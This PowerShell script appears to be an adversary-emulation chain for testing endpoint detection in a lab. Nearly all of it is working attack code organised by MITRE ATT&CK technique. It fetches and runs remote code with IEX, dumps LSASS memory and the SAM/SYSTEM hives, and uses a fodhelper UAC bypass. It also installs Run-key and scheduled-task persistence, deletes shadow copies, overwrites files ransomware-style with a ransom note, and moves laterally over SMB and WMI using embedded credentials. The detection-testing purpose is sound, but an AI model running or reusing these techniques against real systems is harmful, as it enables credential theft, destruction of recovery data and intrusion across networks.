$ErrorActionPreference = 'SilentlyContinue'
[Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12
$tmp = 'C:\Windows\Temp'

# Run an external tool as a child process with a hard timeout so nothing hangs the chain.
function Run($file, $args, $timeoutSec) {
    try {
        $p = Start-Process -FilePath $file -ArgumentList $args -PassThru -WindowStyle Hidden
        if (-not $p.WaitForExit($timeoutSec * 1000)) { $p.Kill() }
    } catch {}
}

Write-Output '### SINGLIFE EDR CHAIN START (exploit-delivered) ###'

# ---- P0  Discovery (T1082 / T1033 / T1087) ----
Write-Output '== P0 Discovery =='
cmd /c "whoami /all"                        | Out-Null
cmd /c "net user"                           | Out-Null
cmd /c "net localgroup administrators"      | Out-Null
cmd /c "ipconfig /all"                      | Out-Null
cmd /c "tasklist"                           | Out-Null

# ---- P1  Malware execution (WildFire test PE) ----
Write-Output '== P1 WildFire malware =='
try { Invoke-WebRequest 'https://wildfire.paloaltonetworks.com/publicapi/test/pe' -OutFile "$tmp\wf.exe" -UseBasicParsing } catch {}
Run "$tmp\wf.exe" '' 10

# ---- P2  Fileless / PowerShell / AMSI (T1059.001) ----
Write-Output '== P2 Fileless PowerShell =='
$amsi = 'AMSI Test Sample: 7e72c3ce-861b-4339-8740-0ac1484c1386'
try { Invoke-Expression $amsi } catch {}
$enc = [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes('whoami; Get-Process lsass | Out-Null'))
Run "powershell.exe" "-NoProfile -EncodedCommand $enc" 15
try {
    $j = Start-Job { IEX (New-Object Net.WebClient).DownloadString('https://raw.githubusercontent.com/redcanaryco/invoke-atomicredteam/master/install-atomicredteam.ps1') }
    Wait-Job $j -Timeout 30 | Out-Null
    Remove-Job $j -Force
} catch {}

# ---- P3  LOLBins + Credential Access (T1218.011 / T1003.001 / T1003.002) ----
Write-Output '== P3 Credential Access (LSASS + SAM) =='
$lp = (Get-Process lsass).Id
Run "rundll32.exe" "C:\Windows\System32\comsvcs.dll, MiniDump $lp $tmp\lsass.dmp full" 30
Run "reg.exe" "save HKLM\SAM $tmp\sam.save /y" 15
Run "reg.exe" "save HKLM\SYSTEM $tmp\system.save /y" 20
cmd /c "cmdkey /list"  | Out-Null
cmd /c "vaultcmd /list" | Out-Null

# ---- P4  Privilege Escalation (T1548.002 fodhelper UAC bypass) ----
Write-Output '== P4 Privilege Escalation (fodhelper) =='
reg add "HKCU\Software\Classes\ms-settings\Shell\Open\command" /d "cmd.exe /c whoami > $tmp\uac_proof.txt" /f | Out-Null
reg add "HKCU\Software\Classes\ms-settings\Shell\Open\command" /v DelegateExecute /d "" /f | Out-Null
Run "fodhelper.exe" '' 8
reg delete "HKCU\Software\Classes\ms-settings" /f | Out-Null

# ---- P5  Persistence (T1547.001 Run key / T1053.005 Scheduled Task) ----
Write-Output '== P5 Persistence =='
reg add "HKCU\Software\Microsoft\Windows\CurrentVersion\Run" /v Updater /d "$tmp\wf.exe" /f | Out-Null
schtasks /create /tn OneDriveSync /tr calc.exe /sc onlogon /f | Out-Null

# ---- P6  Inhibit Recovery (T1490 vssadmin) ----
Write-Output '== P6 Inhibit Recovery (vssadmin) =='
Run "vssadmin.exe" "delete shadows /all /quiet" 20

# ---- P7  Ransomware canary (behavioral mass file modification) ----
Write-Output '== P7 Ransomware canary =='
$cdir = "$tmp\canary"
New-Item -ItemType Directory -Force -Path $cdir | Out-Null
1..150 | ForEach-Object { Set-Content -Path "$cdir\doc_$_.txt" -Value ('sensitive-data ' * 40) }
$rng = New-Object Random
Get-ChildItem $cdir -Filter *.txt | ForEach-Object {
    $b = New-Object byte[] 4096
    $rng.NextBytes($b)
    [IO.File]::WriteAllBytes($_.FullName, $b)
    Rename-Item $_.FullName "$($_.FullName).locked"
}
Set-Content -Path "$cdir\README_RESTORE_FILES.txt" -Value 'All your files have been encrypted. Send 1 BTC to recover them.'

# ---- P8  Lateral Movement to box2 (T1021.002 / T1570 / T1047 / T1059.001) ----
# NOTE: $target / $rhost are the CURRENT lab box2 values; update if box2 is rebuilt.
#       $pw is injected at stage time from `terraform output -raw lab_admin_password`
#       (see ../README.md "Staging"). Never commit the real password.
Write-Output '== P8 Lateral Movement to box2 =='
$target = '172.31.22.176'
$rhost  = 'EC2AMAZ-N8NUHA2'
$u      = 'labadmin'
$pw     = '__LABPW__'
$sec    = ConvertTo-SecureString $pw -AsPlainText -Force
$cred   = New-Object System.Management.Automation.PSCredential ("$rhost\$u", $sec)
# T1021.002 admin-share auth
cmd /c "net use \\$target\C$ /user:$rhost\$u $pw" | Out-Null
# T1570 lateral tool transfer (copy the WildFire PE to box2)
Copy-Item "$tmp\wf.exe" "\\$target\C$\Windows\Temp\wf.exe" -Force
# T1047 WMI remote proc: whoami proof
Invoke-WmiMethod -ComputerName $target -Credential $cred -Class Win32_Process -Name Create -ArgumentList "cmd.exe /c whoami > C:\Windows\Temp\pwned2.txt" | Out-Null
# T1047 + T1204 WMI remote execute transferred malware on box2
Invoke-WmiMethod -ComputerName $target -Credential $cred -Class Win32_Process -Name Create -ArgumentList "C:\Windows\Temp\wf.exe" | Out-Null
# T1059.001 WMI remote encoded PowerShell (AMSI) on box2
$inner = "`$s='AMSI Test Sample: 7e72c3ce-861b-4339-8740-0ac1484c1386'; IEX `$s; whoami > C:\Windows\Temp\amsi_from_box1.txt"
$b2enc = [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes($inner))
Invoke-WmiMethod -ComputerName $target -Credential $cred -Class Win32_Process -Name Create -ArgumentList "powershell.exe -NoProfile -ExecutionPolicy Bypass -EncodedCommand $b2enc" | Out-Null
cmd /c "net use \\$target\C$ /delete /y" | Out-Null

Write-Output '### SINGLIFE EDR CHAIN COMPLETE (P0-P8) ###'
